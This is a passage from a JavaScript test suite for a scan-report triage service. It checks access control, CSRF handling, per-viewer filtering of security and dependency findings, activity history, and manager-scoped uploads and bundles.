  assert.deepEqual(await actors('f'), [{ actorId: null, actorLogin: 'alice', actorName: null }])
  await db.setTriage('legacy', { flagged: true }, null, null, 5)
  assert.deepEqual(await actors('legacy'), [{ actorId: null, actorLogin: null, actorName: null }])
})

test('db: permanent triage deletion rolls back current rows if history deletion fails', async (t) => {
  const { path, db } = await openDbFile(t)
  await db.setTriage('deleted', { comment: 'Must be atomic' }, null, 'writer', 100)
  await db.setTriage('retained', { fix: 'Keep this' }, null, 'writer', 101)
  await db.setTriage('history-only', { comment: 'Legacy history' }, null, 'writer', 102)
  const raw = new DatabaseSync(path)
  t.after(() => raw.close())
  // Reproduce a legacy orphan and inject a failure in the second DELETE.
  raw.exec("DELETE FROM managed_finding_triage WHERE finding_id = 'history-only'")
  raw.exec(`CREATE TRIGGER fail_history_delete BEFORE DELETE ON managed_finding_triage_event
    BEGIN SELECT RAISE(ABORT, 'test history deletion failure'); END`)
  await assert.rejects(db.deleteTriage(['deleted']), /test history deletion failure/u)
  assert.equal((await db.listTriage(['deleted'])).length, 1, 'the first DELETE is rolled back')
  assert.equal((await db.listTriageHistory('deleted', 10)).length, 1)
  raw.exec('DROP TRIGGER fail_history_delete')
  assert.equal(await db.deleteTriage(['deleted', 'deleted', 'history-only']), 1, 'the count describes current annotations, not event rows')
  assert.deepEqual(await db.listTriageHistory('deleted', 10), [])
  assert.deepEqual(await db.listTriageHistory('history-only', 10), [])
  assert.equal((await db.listTriage(['retained'])).length, 1)
  assert.equal((await db.listTriageHistory('retained', 10)).length, 1)
  assert.equal(await db.deleteTriage([]), 0)
})

test('parseTriageEntryPatch: full/partial/null round-trip; malformed values are invalid', () => {
  // Full + partial patches pass through; empty strings count as absent.
  assert.deepEqual(parseTriageEntryPatch({ color: 'red', triage: 'fixed', comment: 'c', fix: 'PR-1', flagged: true }),
    { color: 'red', triage: 'fixed', comment: 'c', fix: 'PR-1', flagged: true })
  assert.deepEqual(parseTriageEntryPatch({ comment: 'only' }), { comment: 'only' })
  assert.deepEqual(parseTriageEntryPatch({ color: '', comment: '' }), {})
  // flagged:false is a real value (the explicit un-flag tombstone), not empty.
  assert.deepEqual(parseTriageEntryPatch({ flagged: false }), { flagged: false })
  // null = clear; unknown keys (e.g. the client-local ignoredReports) are ignored.
  assert.equal(parseTriageEntryPatch(null), null)
  assert.deepEqual(parseTriageEntryPatch({ fix: 'x', ignoredReports: ['r.json'] }), { fix: 'x' })
  // Malformed: unknown bucket, over-cap strings, non-boolean flag, non-objects.
  assert.equal(parseTriageEntryPatch({ triage: 'wizard' }), 'invalid')
  assert.equal(parseTriageEntryPatch({ comment: 'x'.repeat(10_001) }), 'invalid')
  assert.equal(parseTriageEntryPatch({ color: 'x'.repeat(51) }), 'invalid')
  assert.equal(parseTriageEntryPatch({ flagged: 'yes' }), 'invalid')
  assert.equal(parseTriageEntryPatch({ color: 42 }), 'invalid')
  assert.equal(parseTriageEntryPatch('red'), 'invalid')
  assert.equal(parseTriageEntryPatch([]), 'invalid')
})

// A report on repository 7 with an own / dependency / security finding, and
// its readers by login: alice, an admin in no team; in Blue, which has the
// repository, bob (may triage, sees security but not dependencies), carol
// (may view, sees dependencies but not security) and dave (no access); erin
// (may triage) in Green, whose repository 8 has no report; and frank, a
// manager in no team.
async function reportTriageFixture(t, deps) {
  const db = openDb(t), now = Date.now(), reportStore = fakeBlobStore()
  const sessions = await signInAs(db, { alice: 'admin', bob: 'triage', carol: 'view', dave: 'none', erin: 'triage', frank: 'manage' }, { now })
  const { alice, bob, carol, dave, erin } = sessions
  await db.selectRepo(connected, now)
  await db.selectRepo(otherRepo, now)
  const blue = await addTeam(db, 'Blue', 7, null, [bob, seesSecurity], [carol, seesDependencies], [dave, seesAll])
  const green = await addTeam(db, 'Green', 8, null, [erin, seesAll])
  const reportId = await addReport(db, reportStore, { source: 'native', findings: ownDepSec }, { uploadedBy: alice.userId, uploadedByLogin: 'alice' }, now)
  const request = serverOf(db, { reportStore, ...deps })
  const teamOf = new Map([[bob, blue], [carol, blue], [dave, blue], [erin, green]])
  return { ...sessions, db, reportStore, request, now, blue, green, reportId,
    // A report's triage as `session` asks for it, naming their team where they are in one.
    triage: (session, { id = reportId, path = '', query = {}, ...options } = {}) =>
      request(`/api/reports/${id}/triage${path}?${new URLSearchParams({ ...query, ...teamOf.has(session) ? { team: teamOf.get(session) } : {} })}`, { session, ...options }) }
}

for (const permission of ['dependencies', 'security']) {
  for (const operation of ['entries', 'history', 'write']) {
    test(`triage ${operation} rechecks ${permission} visibility after a cold report read`, async t => {
      const { db, reportStore, now, blue, alice, bob, triage } = await reportTriageFixture(t)
      await db.setTeamMember(blue, bob.userId, seesAll)
      const hidden = permission === 'dependencies' ? 'dep' : 'sec'
      for (const id of ['own', hidden]) await db.setTriage(id, { fix: `before ${id}` }, alice.userId, 'alice', now)
      const before = await db.listTriage(['own', hidden])
      const beforeHistory = await db.listTriageHistory(hidden, 20)
      const gate = Promise.withResolvers(), started = Promise.withResolvers()
      const { get } = reportStore
      let reads = 0
      reportStore.get = async id => {
        if (reads++ === 0) { started.resolve(); await gate.promise }
        return get(id)
      }
      const response = triage(bob, {
        entries: {}, history: { path: '/history', query: { finding: hidden } },
        write: { body: { entries: { own: { fix: 'must not partially write' }, [hidden]: { fix: 'revoked' } } } },
      }[operation])
      await started.promise
      await db.setTeamMember(blue, bob.userId, { ...seesAll, [permission]: false })
      gate.resolve()
      assert.deepEqual(await response, { status: 404, body: { error: 'workspace-changed' } })
      assert.deepEqual(await db.listTriage(['own', hidden]), before)
      assert.deepEqual(await db.listTriageHistory(hidden, 20), beforeHistory)
      // The still-visible finding remains usable, including through the cache.
      assert.equal((await triage(bob, { body: { entries: { own: { fix: 'allowed' } } } })).status, 200)
    })
  }
}

test('workspace history enforces roles and current report access before search, totals, and pagination', async (t) => {
  const { db, request, now, blue, alice: admin, bob, carol, dave, frank: manager, reportId } = await reportTriageFixture(t)
  const path = '/api/admin/history'
  assert.equal((await request(path)).status, 401)
  for (const session of [bob, carol, dave]) assert.equal((await request(path, { session })).status, 403)
  assert.equal((await request(path, { session: admin, method: 'POST', csrf: null })).status, 405)
  for (const query of ['page=0', 'page=Infinity', 'limit=0', 'limit=101', 'limit=1.5', 'kind=unknown', `q=${'a'.repeat(501)}`, `repo=${'r'.repeat(501)}`, `actor=${'a'.repeat(501)}`]) {
    assert.equal((await request(`${path}?${query}`, { session: admin })).status, 400)
  }
  await db.setTriage('own', { color: 'red' }, admin.userId, 'alice', now)
  await db.setTriage('foreign', { color: 'blue' }, dave.userId, 'private-user', now + 1)
  const read = async (session, query = '') => {
    const res = await request(path + query, { session })
    assert.equal(res.status, 200)
    assert.equal(res.headers['cache-control'], 'no-store')
    return res.body
  }
  const total = async (...asked) => (await read(...asked)).total
  assert.equal(await total(manager), 0, 'a manager outside any team sees no activity')
  assert.deepEqual((await read(manager)).filters, { repos: [], users: [] })
  await db.setTeamMember(blue, manager.userId, seesNeither)

  // A private report carries the same globally shared finding. Its name and
  // repository must not leak through the event, its search fields, or totals.
  await db.insertReport(reportRow({ id: 'private-report', filename: 'confidential.json', uploadedBy: admin.userId, repoId: 8, visible: false }), now)
  await db.setTriageEntries([['own', { triage: 'fixed' }]], admin.userId, 'alice', now + 2, 'private-report')
  const seen = await read(manager, '?limit=1')
  assert.equal(seen.total, 3)
  assert.equal(seen.history.length, 1)
  assert.equal(seen.history[0].reportId, reportId)
  assert.equal(seen.history[0].repo, 'o/r')
  assert.doesNotMatch(JSON.stringify(seen), /confidential|private-report|o\/other/u)
  assert.deepEqual(seen.filters, { repos: ['o/r'], users: [{ id: `user:${admin.userId}`, userId: admin.userId, login: 'alice', name: null, detail: null }] })
  for (const [session, query, count] of [
    [manager, '?q=confidential', 0],
    [manager, '?repo=o%2Fother', 0],
    [manager, '?actor=user:unknown', 0],
    [manager, `?actor=user:${dave.userId}`, 0],
    [manager, `?repo=o%2Fr&actor=user:${admin.userId}&kind=triage&limit=1&page=2`, 2],
    [manager, '?kind=upload', 1],
    [admin, `?repo=o%2Fother&actor=user:${admin.userId}&kind=triage`, 1],
    [admin, '?q=confidential&kind=triage', 1],
  ]) assert.equal(await total(session, query), count, query)

  assert.equal((await request(`/api/reports/${reportId}/triage`, { session: admin, body: { entries: { dep: { fix: 'private annotation body' } } } })).status, 200)
  const events = await read(admin, '?kind=triage&q=dep')
  assert.equal(events.history[0].reportId, reportId)
  assert.equal(events.history[0].report, 'scan.json')
  assert.doesNotMatch(JSON.stringify(events), /private annotation body/u)
  await db.setReportVisible(reportId, false)
  assert.equal(await total(manager), 4, 'managers can oversee unpublished reports within their team scopes')
  await db.setReportVisible(reportId, true)
  await db.removeTeamRepo(blue, 7)
  await db.setTeamRepo(blue, 7, 'allowed')
  assert.equal(await total(manager), 0, 'team repository paths are enforced')
  await db.setReportRepo(reportId, 7, 'allowed/subdir')
  assert.equal(await total(manager), 4)
  await db.removeTeamMember(blue, manager.userId)
  assert.equal(await total(manager), 0, 'membership revocation applies without restarting')
})

test('workspace history records successful content and access changes, but not failed or duplicate mutations', async (t) => {
  const { request, blue, alice: session, bob, reportId } = await reportTriageFixture(t)
  const post = (path, body, csrf) => request(`/api/admin/${path}`, { session, csrf, body })
  const twice = async (path, body) => { await post(path, body); await post(path, body) }
  const history = async () => (await request('/api/admin/history', { session })).body.history
  const count = async () => (await history()).length
  const baseline = await count()
  assert.equal((await post('teams/set-repo', { teamId: blue, repoId: 7, path: 'src' })).status, 200)
  assert.equal(await count(), baseline, 'a whole-repository grant already covers every subpath')
  assert.equal((await post('reports/set-visible', { reportId, visible: false }, null)).status, 403)
  assert.equal((await post('reports/set-visible', { reportId: 'missing', visible: true })).status, 404)
  assert.equal(await count(), baseline)
  await twice('reports/set-visible', { reportId, visible: false })
  assert.equal(await count(), baseline + 1)
  await post('reports/set-repo', { reportId, repoId: 8, directory: 'src' })
  await twice('set-role', { userId: bob.userId, role: 'manage' })
  const { id: teamId } = (await post('teams', { name: 'New team' })).body
  await post('teams', { name: 'New team' }) // conflict
  await twice('teams/rename', { teamId, name: 'Renamed team' })
  await twice('teams/set-member', { teamId, userId: bob.userId, security: true })
  await twice('teams/set-repo', { teamId, repoId: 7, path: 'src' })
  await post('teams/remove-repo', { teamId, repoId: 7, path: 'src' })
  await post('teams/remove-member', { teamId, userId: bob.userId })
  await post('teams/delete', { teamId })
  await twice('repositories/select', { repoId: 7, selected: false })
  const entries = await history()
  assert.equal(entries.length, baseline + 11, 'repeated edits and rejected changes add no entries')
  assert.ok(entries.some(entry => entry.kind === 'visibility' && entry.report === 'scan.json'))
  assert.ok(entries.some(entry => entry.action.includes("bob's role to manage")))
  assert.ok(entries.some(entry => entry.action.includes('deleted team Renamed team')))
  assert.ok(entries.every(entry => entry.actor === 'alice'))

  await post('reports/set-repo', { reportId, repoId: null })
  const detachedCount = await count()
  await post('reports/set-repo', { reportId, repoId: null, directory: 'ignored/when/detached' })
  assert.equal(await count(), detachedCount, 'detached reports always store an empty directory')

  const uploadBundle = headers => request('/api/admin/bundles', { session, body: 'archive', headers })
  const bundle = (await uploadBundle({ 'x-bundle-filename': 'archive.zip' })).body
  const afterUpload = await count()
  await uploadBundle()
  assert.equal(await count(), afterUpload, 'deduplicated uploads produce one event')
  await post('bundles/set-repo', { bundleId: bundle.id, repoId: 8 })
  for (const path of [`bundles/${bundle.id}`, `reports/${reportId}`]) assert.equal((await request(`/api/admin/${path}`, { session, method: 'DELETE' })).status, 200, path)
  const deleted = await history()
  assert.ok(deleted.some(entry => entry.kind === 'delete' && entry.report === 'scan.json'))
  assert.equal(deleted.filter(entry => entry.kind === 'upload').length, 2, 'uploads survive deletion')
})

test('filterReportContent: a groups-shaped dump is filtered the same way, under its own key', () => {
  const grouped = JSON.stringify({ source: 'native', groups: [
    [{ id: 'a', file: 'src/a.js' }],
    [{ id: 'd', file: 'node_modules/x/y.js' }],
    [{ id: 's', file: 'src/s.js', security: true }, { id: 's2', file: 'src/s2.js' }],
  ] })
  const seen = sees => JSON.parse(filterReportContent(grouped, sees)).groups.map((g) => g[0].id)
  assert.deepEqual(seen(seesSecurity), ['a', 's'])
  assert.equal(JSON.parse(filterReportContent(grouped, seesSecurity)).findings, undefined, 'written back as groups, no findings key invented')
  assert.deepEqual(seen(seesDependencies), ['a', 'd'])
  assert.deepEqual(seen(seesNeither), ['a'])
  assert.equal(filterReportContent(grouped, seesAll), grouped)
})

test('GET /api/reports/<id>/triage: view-gated (401/404), entries filtered to the viewer visible findings', async t => {
  const { db, reportStore, now, alice, bob, carol, dave, erin, frank, triage } = await reportTriageFixture(t)
  const set = (id, entry, when = now) => db.setTriage(id, entry, alice.userId, 'alice', when)
  await set('own', { color: 'red' })
  await set('dep', { triage: 'invalid' })
  await set('sec', { fix: 'urgent', flagged: false })
  // On a finding no report carries: it never shows up.
  await set('elsewhere', { color: 'blue' })

  assert.equal((await triage(null)).status, 401)
  assert.equal((await triage(dave)).status, 403) // role 'none', even in-team
  assert.equal((await triage(erin)).status, 404) // wrong team (no repo 7)
  assert.equal((await triage(frank)).status, 404) // manage, but no membership (the admin surface is his read path)
  assert.equal((await triage(alice, { id: randomUUID() })).status, 404)
  assert.equal((await triage(alice, { method: 'PUT', csrf: null })).status, 405)

  // admin (in no team) sees every entry, unfiltered; flagged:false round-trips.
  assert.deepEqual(await triage(alice), { status: 200, body: { entries: {
    own: { color: 'red' },
    dep: { triage: 'invalid' },
    sec: { fix: 'urgent', flagged: false },
  } } })
  // An entry on a finding stripped for the viewer would leak that the finding
  // exists: 'dep' is withheld from bob, 'sec' from carol.
  for (const [session, visible] of [[bob, ['own', 'sec']], [carol, ['dep', 'own']]]) {
    const res = await triage(session)
    assert.equal(res.status, 200)
    assert.deepEqual(Object.keys(res.body.entries).toSorted(), visible)
  }

  // Entries are per finding id, shared by every report carrying the finding:
  // a re-scan (same repo, 'own' again plus a new finding) reads 'own' as is,
  // and a cleared entry arrives as null — the tombstone, unlike 'new', which
  // the server has never seen.
  const rescan = await addReport(db, reportStore, { source: 'native', findings: [{ id: 'own', file: 'src/a.js' }, { id: 'new', file: 'src/c.js' }] })
  await set('sec', null, now + 1)
  assert.deepEqual((await triage(bob, { id: rescan })).body, { entries: { own: { color: 'red' } } })
  assert.deepEqual((await triage(bob)).body, { entries: { own: { color: 'red' }, sec: null } })

  // A pre-deduplicated (groups-shaped) dump is filtered for the viewer just the
  // same: bob (no dependencies) must not learn of 'dep' through its entry.
  const grouped = await addReport(db, reportStore, { source: 'native', groups: [
    [{ id: 'own', file: 'src/a.js' }, { id: 'own2', file: 'src/a2.js' }],
    [{ id: 'dep', file: 'node_modules/x/y.js' }],
  ] })
  assert.deepEqual((await triage(bob, { id: grouped })).body, { entries: { own: { color: 'red' } } })
  assert.deepEqual((await triage(alice, { id: grouped })).body, { entries: { own: { color: 'red' }, dep: { triage: 'invalid' } } })
})

test('POST /api/reports/<id>/triage: CSRF + role/membership gating, validation, visibility, clear + overwrite', async t => {
  const { db, reportStore, alice, bob, carol, dave, erin, frank, triage } = await reportTriageFixture(t)
  const post = async (session, entries, options) => (await triage(session, { ...options, body: { entries } })).status
  const read = async session => (await triage(session)).body.entries

  // Gating: CSRF missing → 403; role below 'triage' (carol view / dave none)
  // and a triage-role NON-member (erin) → 404 — existence and denial both hidden.
  assert.equal(await post(bob, { own: null }, { csrf: null }), 403)
  assert.equal(await post(carol, { own: null }), 404)
  assert.equal(await post(dave, { own: null }), 403)
  assert.equal(await post(erin, { own: null }), 404)
  // ...and so does a manage-role NON-member: nobody writes triage on a report
  // they can't read through this plane (write ⊆ read).
  assert.equal(await post(frank, { own: null }), 404)
  // Validation: bad body shape, malformed entry, over the entry-count cap.
  assert.equal(await post(bob, []), 400)
  assert.equal(await post(bob, { own: { triage: 'wizard' } }), 400)
  assert.equal(await post(bob, Object.fromEntries(Array.from({ length: 201 }, (_, i) => [`f${i}`, null]))), 400)
  // bob may not touch 'dep' — his permissions strip it from the report, so a
  // write to it 404s without revealing the finding exists (through a
  // groups-shaped dump of the same findings just the same)...
  assert.equal(await post(bob, { dep: { color: 'red' } }), 404)
  const id = await addReport(db, reportStore, { source: 'native', groups: [[{ id: 'own', file: 'src/a.js' }], [{ id: 'dep', file: 'node_modules/x/y.js' }]] })
  assert.equal(await post(bob, { dep: { color: 'red' } }, { id }), 404)
  assert.equal(await post(bob, { own: { color: 'red' } }, { id }), 200)
  // ...while the admin (unrestricted) may annotate it — but not a finding the
  // report doesn't carry: the report is the scope, even for an admin.
  assert.equal(await post(alice, { dep: { color: 'gray' } }), 200)
  assert.equal(await post(alice, { elsewhere: { color: 'gray' } }), 404)

  // bob (triage role) writes two entries; flagged:false lands as false.
  const written = { own: { color: 'red', flagged: false }, sec: { triage: 'fixed', fix: 'patched upstream' } }
  assert.equal(await post(bob, written), 200)
  assert.deepEqual(await read(bob), written)
  assert.equal((await db.listTriage(['own']))[0].updatedByLogin, 'bob')

  // End-to-end read plane: carol (view role, dependencies-only) sees bob's
  // 'own' entry + the admin's 'dep' one; the security entry stays withheld.
  assert.deepEqual(await read(carol), { own: { color: 'red', flagged: false }, dep: { color: 'gray' } })

  // Whole-entry overwrite drops the fields the replacement doesn't carry.
  assert.equal(await post(bob, { sec: { fix: 'still open' } }), 200)
  assert.deepEqual((await read(bob)).sec, { fix: 'still open' })
  // null clears an entry — which reads back as null (the tombstone), so a
  // reader adopts the clear rather than mistaking it for never-set.
  assert.equal(await post(bob, { own: null }), 200)
  assert.equal((await read(bob)).own, null)

  // The trail behind it: GET …/triage/history?finding=<id> is gated like the
  // entries (401; 404 for a non-member; a stripped finding 404s; 400 without a
  // finding) and lists bob's writes on 'own' newest first, attributed to him.
  const history = (session, finding, options) => triage(session, { ...options, path: '/history', query: finding == null ? {} : { finding } })
  assert.equal((await history(null, 'own')).status, 401)
  assert.equal((await history(erin, 'own')).status, 404)
  assert.equal((await history(bob, 'dep')).status, 404)
  assert.equal((await history(bob)).status, 400)
  assert.equal((await history(bob, 'own', { method: 'POST', csrf: null })).status, 405)
  const { finding, events } = (await history(bob, 'own')).body
  assert.equal(finding, 'own')
  assert.deepEqual(events.map((e) => [e.actorId, e.actorLogin, e.actorName, e.entry]), [
    [bob.userId, 'bob', null, null],
    [bob.userId, 'bob', null, { color: 'red', flagged: false }],
    [bob.userId, 'bob', null, { color: 'red' }], // the grouped-report write above
  ])
  assert.ok(events[0].seq > events[1].seq)
  // The admin's write on 'dep' is in dep's trail — readable by the admin, not bob.
  assert.deepEqual((await history(alice, 'dep')).body.events.map((e) => [e.actorLogin, e.entry]), [['alice', { color: 'gray' }]])
})

// The triage fixture with frank a manager of Blue, whose access is only of
// `src` in the repository, the report in `src/app`; and requests as him and as alice.
async function managerContentFixture(t, deps) {
  const f = await reportTriageFixture(t, deps), { db, blue, request, alice, frank } = f
  await db.setTeamMember(blue, frank.userId, seesNeither)
  await db.removeTeamRepo(blue, 7)
  await db.setTeamRepo(blue, 7, 'src')
  await db.setReportRepo(f.reportId, 7, 'src/app')
  const asManager = (url, options) => request(url, { session: frank, ...options })
  return { ...f, asManager, asAdmin: (url, options) => request(url, { session: alice, ...options }),
    get: async url => (await asManager(url)).body,
    post: async (path, body) => (await asManager(`/api/admin/${path}`, { body })).status,
    remove: async path => (await asManager(`/api/admin/${path}`, { method: 'DELETE' })).status }
}

test('managers manage unpublished reports only inside team repository paths, including reads, moves, triage and revocation', async (t) => {
  const { db, reportStore, now, blue, alice, frank, reportId, asManager, asAdmin, get, post, remove } = await managerContentFixture(t)
  const reads = id => [`/api/admin/reports/${id}`, `/api/reports/${id}`, `/api/reports/${id}/triage`]
  for (const [id, repoId, repoDirectory] of [['other', 8, 'src/app'], ['sibling', 7, 'src-other'], ['root', 7, ''], ['unassigned', null, '']]) {
    await db.insertReport(reportRow({ id, repoId, repoDirectory, uploadedBy: alice.userId }), now)
    await reportStore.put(id, Buffer.from('{}'))
    for (const path of reads(id)) assert.equal((await asManager(path)).status, 404, path)
    assert.equal(await post('reports/set-visible', { reportId: id, visible: true }), 404)
    assert.equal(await post('reports/set-repo', { reportId: id, repoId: 7, directory: 'src' }), 404)
    assert.equal(await remove(`reports/${id}`), 404)
    assert.ok(await db.getReport(id), 'denied deletion keeps metadata')
    assert.ok(await reportStore.get(id), 'denied deletion keeps bytes')
  }
  await db.setReportVisible(reportId, false)
  const catalogue = await get('/api/admin/reports')
  assert.deepEqual(catalogue.reports.map(r => r.id), [reportId])
  assert.deepEqual(catalogue.repos, [{ repoId: 7, fullName: 'o/r' }])
  assert.deepEqual(catalogue.repoScopes, [{ repoId: 7, path: 'src' }])
  assert.ok((await get('/api/teams')).teams.some(team => team.reports.some(r => r.id === reportId)))
  for (const path of reads(reportId)) assert.equal((await asManager(path)).status, 200, path)
  assert.equal((await asManager(`/api/reports/${reportId}/triage`, { body: { entries: { own: { color: 'blue' } } } })).status, 200)
  assert.equal(await post('reports/set-visible', { reportId, visible: true }), 200)
  for (const [repoId, directory] of [[8, 'src'], [7, ''], [7, 'src-other']]) assert.equal(await post('reports/set-repo', { reportId, repoId, directory }), 403)
  assert.equal(await post('reports/set-repo', { reportId, repoId: 7, directory: 'src/new' }), 200)
  assert.equal((await asAdmin('/api/admin/reports')).body.reports.length, 5, 'admin still has the entire catalogue')
  await db.removeTeamMember(blue, frank.userId)
  assert.deepEqual((await get('/api/admin/reports')).reports, [])
  assert.equal((await asManager(`/api/admin/reports/${reportId}`)).status, 404)
  assert.equal(await post('reports/set-visible', { reportId, visible: false }), 404)
})

test('manager uploads enforce embedded and explicit repository paths before storing content', async (t) => {
  const { db, blue, frank, asManager } = await managerContentFixture(t)
  const upload = async (body, headers) => (await asManager('/api/admin/reports', { body: { findings: [], ...body }, headers })).status
  const before = (await db.listReports()).length
  for (const headers of [at(8, 'src'), at(7), at(7, 'src2')]) assert.equal(await upload({}, headers), 403)
  assert.equal(await upload({ repo: { github: 'o/other', directory: 'src' } }, at(7, 'src')), 403, 'headers cannot override embedded private metadata')
  assert.equal(await upload({ repo: { github: 'o/r', directory: 'src/app' } }), 201)
  assert.equal(await upload({ source: 'explicit' }, at(7, 'src')), 201)
  assert.equal(await upload({}), 201, 'managers can own unattached uploads')
  assert.equal((await db.listReports()).length, before + 3)
  await db.removeTeamMember(blue, frank.userId)
  assert.equal(await upload({}, at(7, 'src')), 403)
})

test('manager bundle access, deduplication and report auto-linking respect team scopes', async (t) => {
  const { db, now, blue, asManager, asAdmin, get, post, remove } = await managerContentFixture(t)
  const uploadBundle = (as, body, headers) => as('/api/admin/bundles', { body, headers })
  const uploadReport = async (as, bundle) => (await as('/api/admin/reports', { body: { findings: [], bundleHashes: [bundle.integrity] }, headers: at(7, 'src') })).body
  const linkOf = async id => (await db.listReports()).find(r => r.id === id).bundleId
  const privateUpload = await uploadBundle(asAdmin, 'private bytes', at(8, 'src'))
  assert.equal(privateUpload.status, 201)
  const privateBundle = privateUpload.body
  assert.equal((await uploadBundle(asManager, 'private bytes', at(7, 'src'))).status, 409)
  const unattached = await uploadBundle(asManager, 'new bytes')
  assert.equal(unattached.status, 201)
  assert.equal(await remove(`bundles/${unattached.body.id}`), 200)
  assert.equal((await uploadBundle(asManager, 'new bytes', at(8, 'src'))).status, 403)
  assert.equal((await asManager(`/api/admin/bundles/${privateBundle.id}`)).status, 404)
  assert.equal(await remove(`bundles/${privateBundle.id}`), 404)
  assert.equal(await post('bundles/set-repo', { bundleId: privateBundle.id, repoId: 7 }), 404)
  const legacy = await uploadReport(asAdmin, privateBundle)
  const safeList = (await get('/api/admin/reports')).reports.find(r => r.id === legacy.id)
  assert.equal(safeList.bundleId, null, 'legacy cross-scope links do not expose private bundle IDs or names')
  assert.equal(safeList.bundleFilename, null)
  assert.equal((await uploadReport(asManager, privateBundle)).bundleId, null, 'new reports never resolve inaccessible bundle hashes')
  const bundleHash = bundleIntegrity(Buffer.from('future bytes'))
  for (const [id, repoId, repoDirectory] of [['allowed-link', 7, 'src'], ['private-link', 8, 'src'], ['sibling-link', 7, 'elsewhere']]) {
    await db.insertReport(reportRow({ id, repoId, repoDirectory, bundleIntegrity: bundleHash }), now)
  }
  const allowed = (await uploadBundle(asManager, 'future bytes', at(7, 'src'))).body
  assert.deepEqual([await linkOf('allowed-link'), await linkOf('private-link'), await linkOf('sibling-link')], [allowed.id, null, null])
  assert.deepEqual((await get('/api/admin/bundles')).bundles.map(b => b.id), [allowed.id])
  assert.equal((await asManager(`/api/admin/bundles/${allowed.id}`)).status, 200)
  assert.equal(await post('bundles/set-repo', { bundleId: allowed.id, repoId: 8 }), 403)
  assert.equal(await post('bundles/set-repo', { bundleId: allowed.id, repoId: null }), 200)
  assert.equal(await post('bundles/set-repo', { bundleId: allowed.id, repoId: 7, directory: 'src' }), 200)
  await db.setReportRepo('sibling-link', 7, 'src/new')
  const ownTeam = async () => (await get('/api/teams')).teams.find(team => team.id === blue)
  const beforeRepair = await ownTeam()
  assert.equal((await uploadBundle(asManager, 'future bytes', at(7, 'src'))).status, 200)
  assert.equal(await linkOf('sibling-link'), allowed.id, 'dedup reconciles reports that became accessible since the original upload')
  const afterRepair = await ownTeam()
  assert.deepEqual(afterRepair.bundles, beforeRepair.bundles, 'dedup leaves the bundle catalog unchanged')
  for (const report of beforeRepair.reports) {
    const updated = afterRepair.reports.find(r => r.id === report.id)
    if (report.id === 'sibling-link') assert.notEqual(updated.cacheKey, report.cacheKey, 'repaired source links invalidate the report cache key')
    else assert.deepEqual(updated, report, 'unaffected reports keep their cache keys')
  }
  assert.equal(await remove(`bundles/${allowed.id}`), 200)
  assert.ok(await db.getBundle(privateBundle.id))
})

test('a bundle\'s usage names the reports linked to it or declaring it, counting those the manager cannot read', async (t) => {
  const { db, now, alice, carol, frank, request, asManager, asAdmin, remove } = await managerContentFixture(t)
  const usage = async (id, as = asManager) => {
    const { status, body } = await as(`/api/admin/bundles/${id}/usage`)
    return status === 200 ? body : status
  }
  const uploadBundle = async (body, repoId = 7) => (await asAdmin('/api/admin/bundles', { body, headers: at(repoId, 'src') })).body
  const bundle = await uploadBundle('used bytes')
  const other = await uploadBundle('other bytes')
  const unused = await uploadBundle('unused bytes')
  const privateBundle = await uploadBundle('private bytes', 8)
  for (const [id, repoId, { integrity }, bundleId, offset, { userId } = alice] of [
    ['linked', 7, bundle, bundle.id, 4], ['declared', 7, bundle, null, 3], ['private', 8, bundle, bundle.id, 2],
    ['own', 8, bundle, bundle.id, 1, frank], ['elsewhere', 7, other, other.id, 0],
  ]) await db.insertReport(reportRow({ id, filename: `${id}.json`, repoId, repoDirectory: 'src', bundleId, bundleIntegrity: integrity, uploadedBy: userId }), now + offset)

  const named = (id, linked = true) => ({ id, filename: `${id}.json`, linked })
  assert.deepEqual(await usage(bundle.id, asAdmin), { bundleId: bundle.id, otherReports: 0, reports: [named('linked'), named('declared', false), named('private'), named('own')] },
    'newest first, a declared integrity without the link included')
  assert.deepEqual(await usage(bundle.id), { bundleId: bundle.id, otherReports: 1, reports: [named('linked'), named('declared', false), named('own')] },
    'a report outside the manager\'s access is counted, not named; their own uploads they read anywhere')
  assert.deepEqual(await usage(unused.id), { bundleId: unused.id, reports: [], otherReports: 0 })
  assert.equal(await usage(privateBundle.id), 404, 'as the delete: only a bundle the manager can manage')
  assert.equal(await usage(randomUUID(), asAdmin), 404)
  assert.equal(await usage(bundle.id, url => request(url, { session: carol })), 403, 'viewers manage no bundles')
  assert.equal((await asManager(`/api/admin/bundles/${bundle.id}/usage`, { body: '{}' })).status, 405)

  assert.equal(await remove(`bundles/${bundle.id}`), 200)
  assert.equal(await usage(bundle.id, asAdmin), 404)
  assert.deepEqual((await db.listReportsForBundle(bundle.id, bundle.integrity)).map(r => [r.id, r.bundleId]), [['linked', null], ['declared', null], ['private', null], ['own', null]],
    'deleted, its reports keep the integrity a re-upload links again')
})

test('manager history includes scoped content changes and deletions, excludes repository and access administration, and rechecks grants', async (t) => {
  const { db, now, blue, frank, reportId, asManager, asAdmin, get, post, remove } = await managerContentFixture(t)
  const history = (query = '') => get('/api/admin/history' + query)
  const total = async query => (await history(query)).total
  await db.recordActivity({ kind: 'repository', actor: 'alice', action: 'deactivated repository', repo: 'o/r' }, now)
  await db.recordActivity({ kind: 'access', actor: 'alice', action: 'changed team membership', repo: 'o/r' }, now)
  await post('reports/set-visible', { reportId, visible: false })
  const bundle = (await asManager('/api/admin/bundles', { body: 'archive', headers: at(7, 'src') })).body
  await db.recordActivity({ kind: 'repository', actor: 'alice', action: 'assigned from private/repository', bundleId: bundle.id, report: 'old-private-name.zip', repo: 'private/repository' }, now)
  assert.equal(await total('?kind=upload'), 2)
  assert.equal(await total('?kind=visibility'), 1)
  assert.equal(await total('?kind=access'), 0)
  const assignments = await history('?kind=repository')
  assert.equal(assignments.total, 1)
  assert.equal(assignments.history[0].report, 'bundle')
  assert.doesNotMatch(JSON.stringify(assignments), /private|deactivated/u)
  assert.equal(await total('?q=private'), 0)
  await db.setBundleRepo(bundle.id, 8)
  assert.equal(await total('?kind=repository'), 0, 'moving content out of scope also removes its history')
  await db.setBundleRepo(bundle.id, 7, 'src')
  assert.equal(await remove(`reports/${reportId}`), 200)
  assert.equal(await remove(`bundles/${bundle.id}`), 200)
  assert.equal(await total('?kind=delete&limit=1'), 2, 'deletion scopes survive the content row')
  await db.removeTeamRepo(blue, 7)
  await db.setTeamRepo(blue, 7, 'other-path')
  assert.equal(await total('?kind=delete'), 0, 'report and bundle deletions both require the original path grant')
  await db.removeTeamMember(blue, frank.userId)
  assert.equal(await total(), 0)
  const admin = (await asAdmin('/api/admin/history')).body.history
  assert.ok(admin.some(entry => entry.action === 'deactivated repository'))
